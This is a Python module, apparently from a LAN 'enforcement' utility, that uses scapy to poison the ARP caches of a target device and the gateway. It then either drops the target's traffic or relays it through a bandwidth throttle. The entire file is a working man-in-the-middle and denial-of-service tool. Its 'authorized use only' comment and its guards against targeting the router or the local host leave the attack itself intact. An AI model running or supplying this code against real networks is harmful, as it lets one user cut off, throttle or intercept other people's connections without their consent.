# admin enforcement on the local lan: terminate or rate-limit a device via arp spoofing
#
# this positions this machine between a target and the gateway by poisoning their arp
# caches, then either drops the target's traffic (terminate) or forwards it through a
# token bucket (bandwidth limit). it only works for devices on the local network and
# refuses the gateway and this machine. requires admin rights and npcap (scapy).
#
# authorized use only: run this against devices on a network you administer.
import ipaddress
import threading
import time

from core import discovery
from utils.system import is_admin

# how often the spoofed arp replies are resent; caches time out, so they must be refreshed
POISON_INTERVAL = 2.0
# how many corrective arp replies to send when restoring a device
HEAL_ROUNDS = 5


# raised when enforcement cannot run (no admin, no npcap) or a target is not allowed
class EnforcementError(Exception):
    pass


# one active enforcement against a single target; the thread keeps the arp cache poisoned
class Job:
    def __init__(self, enforcer, target_ip, target_mac, mode, kbps=0):
        self.enforcer = enforcer
        self.target_ip = target_ip
        self.target_mac = target_mac
        self.mode = mode
        self.kbps = kbps
        self.stop_event = threading.Event()
        self.thread = threading.Thread(target=self.run, daemon=True)
        self.forwarder = None

    # starts poisoning, and for a limit also starts the throttling forwarder
    def start(self):
        if self.mode == "limit":
            self.forwarder = Forwarder(self.enforcer, self.target_ip, self.target_mac, self.kbps)
            self.forwarder.start()
        self.thread.start()

    # resends the spoofed arp replies until stopped
    def run(self):
        from scapy.all import ARP, Ether, sendp
        gateway_ip, our_mac, iface = self.enforcer.gateway_ip, self.enforcer.our_mac, self.enforcer.iface
        # tell the target that the gateway is at our mac, and the gateway that the target is
        to_target = Ether(dst=self.target_mac) / ARP(op=2, psrc=gateway_ip, hwsrc=our_mac,
                                                      pdst=self.target_ip, hwdst=self.target_mac)
        to_gateway = Ether(dst=self.enforcer.gateway_mac) / ARP(op=2, psrc=self.target_ip, hwsrc=our_mac,
                                                                pdst=gateway_ip, hwdst=self.enforcer.gateway_mac)
        while not self.stop_event.is_set():
            sendp([to_target, to_gateway], iface=iface, verbose=0)
            self.stop_event.wait(POISON_INTERVAL)

    # stops this job and repairs both arp caches so traffic flows normally again
    def stop(self):
        self.stop_event.set()
        if self.forwarder:
            self.forwarder.stop()
        self.thread.join(timeout=POISON_INTERVAL + 1)
        self.heal()

    # sends the real mac addresses back to the target and gateway to undo the poisoning
    def heal(self):
        try:
            from scapy.all import ARP, Ether, sendp
            fix_target = Ether(dst=self.target_mac) / ARP(op=2, psrc=self.enforcer.gateway_ip,
                                                          hwsrc=self.enforcer.gateway_mac,
                                                          pdst=self.target_ip, hwdst=self.target_mac)
            fix_gateway = Ether(dst=self.enforcer.gateway_mac) / ARP(op=2, psrc=self.target_ip,
                                                                     hwsrc=self.target_mac,
                                                                     pdst=self.enforcer.gateway_ip,
                                                                     hwdst=self.enforcer.gateway_mac)
            for _ in range(HEAL_ROUNDS):
                sendp([fix_target, fix_gateway], iface=self.enforcer.iface, verbose=0)
                time.sleep(0.2)
        except Exception:
            pass


# forwards a throttled target's packets in userspace so it stays online but capped;
# os ip forwarding stays off, so every packet passes through this token bucket
class Forwarder:
    def __init__(self, enforcer, target_ip, target_mac, kbps):
        self.enforcer = enforcer
        self.target_ip = target_ip
        self.target_mac = target_mac
        self.rate = max(1, kbps) * 1000 / 8  # bytes per second
        self.tokens = self.rate
        self.updated = time.monotonic()
        self.lock = threading.Lock()
        self.sniffer = None

    # starts capturing ip packets addressed to our mac that belong to the target
    def start(self):
        from scapy.all import AsyncSniffer
        # only frames sent to us at layer 2 that carry the target's or its reply traffic
        self.sniffer = AsyncSniffer(iface=self.enforcer.iface, filter="ip", store=False, prn=self.handle)
        self.sniffer.start()

    def stop(self):
        if self.sniffer:
            try:
                self.sniffer.stop()
            except Exception:
                pass

    # waits for enough tokens for a packet of the given size, then allows it
    def throttle(self, size):
        with self.lock:
            now = time.monotonic()
            self.tokens = min(self.rate, self.tokens + (now - self.updated) * self.rate)
            self.updated = now
            if self.tokens < size:
                need = (size - self.tokens) / self.rate
                time.sleep(min(need, 1.0))
                self.tokens = 0
            else:
                self.tokens -= size

    # re-sends a captured packet to its real next hop after the token bucket allows it
    def handle(self, packet):
        from scapy.all import Ether, sendp
        if Ether not in packet or packet[Ether].dst != self.enforcer.our_mac:
            return
        from scapy.all import IP
        if IP not in packet:
            return
        src, dst = packet[IP].src, packet[IP].dst
        # outbound from the target -> send on to the gateway; inbound -> send to the target
        if src == self.target_ip:
            next_mac = self.enforcer.gateway_mac
        elif dst == self.target_ip:
            next_mac = self.target_mac
        else:
            return
        self.throttle(len(packet))
        packet[Ether].src = self.enforcer.our_mac
        packet[Ether].dst = next_mac
        sendp(packet, iface=self.enforcer.iface, verbose=0)


# owns the gateway/interface details and the set of active jobs
class Enforcer:
    def __init__(self, gateway_ip, gateway_mac, local_ip, our_mac, iface, network):
        self.gateway_ip = gateway_ip
        self.gateway_mac = gateway_mac
        self.local_ip = local_ip
        self.our_mac = our_mac
        self.iface = iface
        self.network = network
        self.jobs = {}
        self.lock = threading.Lock()

    # builds an enforcer from the discovery network info, resolving the macs it needs
    @classmethod
    def from_network_info(cls, info):
        local_ip = info["local_ip"]
        gateway_ip = info.get("gateway")
        if not gateway_ip:
            raise EnforcementError("No gateway detected; cannot enforce.")
        from scapy.all import conf, get_if_hwaddr
        iface = conf.route.route(gateway_ip)[0]
        our_mac = discovery.normalize_mac(get_if_hwaddr(iface))
        gateway_mac = resolve_mac(gateway_ip, iface)
        if not gateway_mac:
            raise EnforcementError("Could not find the router's MAC address.")
        network = info.get("network") or discovery.get_network_range(local_ip)
        return cls(gateway_ip, gateway_mac, local_ip, our_mac, iface, network)

    # (ok, reason): whether enforcement can run at all on this machine
    @staticmethod
    def available():
        if not is_admin():
            return False, "Administrator rights are required."
        try:
            import scapy.all  # noqa: F401
        except Exception:
            return False, "Npcap/scapy is required for enforcement."
        return True, ""

    # rejects targets that must never be enforced: the router, this machine, off-subnet ips
    def guard(self, target_ip):
        if target_ip in (self.gateway_ip, self.local_ip):
            raise EnforcementError("Refusing to act on the router or this machine.")
        try:
            if ipaddress.ip_address(target_ip) not in self.network:
                raise EnforcementError("Target is outside the local network.")
        except ValueError:
            raise EnforcementError("Invalid target address.")

    # terminates a device's connection by poisoning without forwarding its traffic
    def block(self, target_ip, target_mac):
        self.start_job(target_ip, target_mac, "block")

    # caps a device's bandwidth to kbps while keeping it online
    def limit(self, target_ip, target_mac, kbps):
        self.start_job(target_ip, target_mac, "limit", kbps)

    # replaces any existing job for the target with a new one in the given mode
    def start_job(self, target_ip, target_mac, mode, kbps=0):
        self.guard(target_ip)
        if not target_mac:
            raise EnforcementError("The device's MAC address is unknown.")
        with self.lock:
            existing = self.jobs.pop(target_ip, None)
        if existing:
            existing.stop()
        job = Job(self, target_ip, discovery.normalize_mac(target_mac), mode, kbps)
        job.start()
        with self.lock:
            self.jobs[target_ip] = job

    # stops enforcing a target and heals its connection
    def restore(self, target_ip):
        with self.lock:
            job = self.jobs.pop(target_ip, None)
        if job:
            job.stop()

    # stops every active job; called on shutdown so no device is left poisoned
    def restore_all(self):
        with self.lock:
            jobs = list(self.jobs.values())
            self.jobs.clear()
        for job in jobs:
            job.stop()

    # {target_ip: mode} for the currently enforced devices
    def active(self):
        with self.lock:
            return {ip: job.mode for ip, job in self.jobs.items()}


# resolves a mac for an ip, trying the arp cache first then an active arp request
def resolve_mac(ip, iface=None):
    cached = discovery.read_arp_table().get(ip)
    if cached:
        return cached
    try:
        from scapy.all import getmacbyip
        mac = getmacbyip(ip)
        return discovery.normalize_mac(mac) if mac else ""
    except Exception:
        return ""
